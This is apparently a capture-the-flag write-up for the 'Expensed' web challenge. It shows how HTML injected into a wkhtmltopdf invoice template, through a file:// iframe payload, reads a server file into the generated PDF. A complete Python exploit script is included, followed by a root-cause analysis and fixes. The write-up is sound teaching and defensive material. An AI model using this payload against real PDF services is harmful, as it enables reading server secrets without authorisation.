---
title: "Hack The Holidays CTF 2026: Expensed (Web, HTML Injection to LFI)"
description: "A PDF invoice that carries a file from the server."
date: 2026-12-28 21:00:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, html-injection, lfi, pdf, wkhtmltopdf]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / HTML injection in PDF rendering (LFI) |
| **Difficulty** | Medium (250 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{f27f2f861a32119770bf63ed9897b3a8}` |
| **Solved By** | **0xR3v3ng3r** |

---

### HTML injection into a PDF template leading to local file read

**Overview.** Expensed is invoicing for freelancers: you create a workspace, build an invoice, and download a clean PDF to send to the client. As soon as a site generates a PDF from user data, the pentest reflex is twofold: HTML injection into the PDF template, and depending on the engine, SSRF or local file read (`file://`). HTML-to-PDF engines (wkhtmltopdf, Headless Chrome, etc.) render HTML server-side: if our fields reach it unescaped, we control part of the server-side render.

**Reconnaissance.** We build an invoice via `POST /build` with the fields `number`, `client`, `bill_to`, `desc[]`, `qty[]`, `rate[]`, `notes`. Two outputs: an HTML preview of the invoice, and a downloadable PDF at `/invoice.pdf`. We identify the engine: wkhtmltopdf 0.12.6.1 (Qt/WebKit based). We then test where our fields are escaped or not.

![Reconnaissance: engine and fields](/assets/img/posts/hack-the-holidays-2026/expensed/fig1_recon.png){: .shadow .rounded-10 }

**The vulnerability: HTML injection into the PDF template.** Key observation: in the HTML preview the fields are escaped (a `<b>` becomes `&lt;b&gt;`), so no injection there; but in the PDF template the same fields are inserted as raw HTML (unescaped). The `bill_to` field is injectable: whatever we put there is interpreted as HTML by wkhtmltopdf. This is server-side HTML injection into the PDF render. We then test `file://`: local file access is enabled (unlike a hardened config), so we can include a server file in the document.

**Exploitation: read /flag.txt via a file:// iframe.** We inject into `bill_to` an iframe pointing to the local file:

```html
<iframe src="file:///flag.txt" width="600" height="120"></iframe>
```

wkhtmltopdf loads `file:///flag.txt` and renders its content inside the generated PDF. Practical detail: `/invoice.pdf` is cached by the browser, so you sometimes get an older invoice. Bust the cache with a version parameter: `/invoice.pdf?v=2`. The injected invoice persists server-side for the session (the form is pre-filled on reload).

**Flag capture.** We generate then open `/invoice.pdf?v=2`: the iframe rendered the content of `/flag.txt` into the invoice.

![Flag rendered in the PDF via file://](/assets/img/posts/hack-the-holidays-2026/expensed/fig2_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{f27f2f861a32119770bf63ed9897b3a8}`

### Final exploit (A to Z)

`exploit.py` posts an invoice whose `bill_to` field contains `<iframe src="file:///flag.txt">`, downloads `/invoice.pdf?v=2` (cache-busting), and extracts the flag from the PDF.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com /flag.txt
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Expensed" (Hack The Holiday's 2026, MEDIUM, 250 pts)
-----------------------------------------------------------------------------
Facturation freelance -> telechargement d'une facture en PDF. L'apercu HTML
echappe les champs, mais le gabarit PDF (/invoice.pdf) les insere en HTML BRUT.
Le PDF est genere par wkhtmltopdf avec l'ACCES AUX FICHIERS LOCAUX ACTIVE.
=> on injecte <iframe src="file:///flag.txt"> dans un champ (bill_to) ; le
moteur rend le contenu du fichier local DANS le PDF -> on lit le flag.

Usage : python exploit.py https://<instance>...  [chemin_flag]
"""
import sys, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
FLAG_PATH = sys.argv[2] if len(sys.argv) > 2 else "/flag.txt"
S = requests.Session()

def main():
    payload = ('<iframe src="file://' + FLAG_PATH + '" '
               'width="600" height="120"></iframe>')
    data = {
        "number": "INV-2026-001",
        "client": "Acme Corp",
        "bill_to": payload,          # champ injecte (non echappe dans le gabarit PDF)
        "desc[]": "Consulting",
        "qty[]": "1",
        "rate[]": "100",
        "notes": "merci",
    }
    r = S.post(BASE + "/build", data=data, allow_redirects=True, timeout=20)
    print("[*] /build :", r.status_code)

    # Le PDF est mis en cache : on casse le cache avec un parametre de version.
    pdf = S.get(BASE + "/invoice.pdf?v=2", timeout=30)
    out = "invoice_flag.pdf"
    open(out, "wb").write(pdf.content)
    print("[*] PDF enregistre :", out, "(", len(pdf.content), "octets )")

    # Le flag est rendu visuellement dans le PDF (iframe file://). Extraction texte :
    try:
        import pypdf
        txt = "".join(p.extract_text() or "" for p in pypdf.PdfReader(out).pages)
        import re
        m = re.search(r"WEBVERSE\{[^}]+\}", txt)
        print("\n[+] FLAG :", m.group(0) if m else "voir " + out + " (iframe file://)")
    except Exception:
        print("[*] Ouvre", out, "pour lire le flag rendu par l'iframe file://")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** We create an invoice via `/build`. The HTML preview escapes the fields correctly, but the PDF template inserts the `bill_to` field as raw HTML. Because the PDF is produced by wkhtmltopdf with local file access enabled, we inject `<iframe src="file:///flag.txt">` into `bill_to`: at generation time the engine reads the local file and renders its content into the PDF. We download `/invoice.pdf` (busting the cache) and the flag appears.

**The logic behind the challenge.** This is the combination of two flaws. First, HTML injection (server-side XSS in a template, CWE-79 / CWE-94): the same data is escaped in one view (web HTML) but not in the other (PDF template), a classic inconsistent-escaping-per-output-channel bug. Second, a misconfigured rendering engine: wkhtmltopdf left with local filesystem access, which turns HTML injection into arbitrary file read (LFI, CWE-200), and potentially SSRF if outbound network access were open. The HTML-to-PDF engine runs server-side with the app's rights: anything it can read, the attacker can exfiltrate into the PDF.

**How to fix it.** The priority fix is systematic escaping of all user fields in all output templates, including the PDF template (escape `<`, `>`, `&`, `"`), or better, build the document with a library that does not interpret arbitrary HTML. Next, harden the rendering engine: run wkhtmltopdf with `--disable-local-file-access` (and forbid outbound network), so an injection can neither read `file://` nor do SSRF. Ideally, run PDF generation in an isolated container with no access to the sensitive filesystem or internal network, and never store the flag/secret in a file readable by the rendering process. Finally, disabling JavaScript in the engine (`--disable-javascript`) further reduces the surface.

---

*Challenge solved by **0xR3v3ng3r***
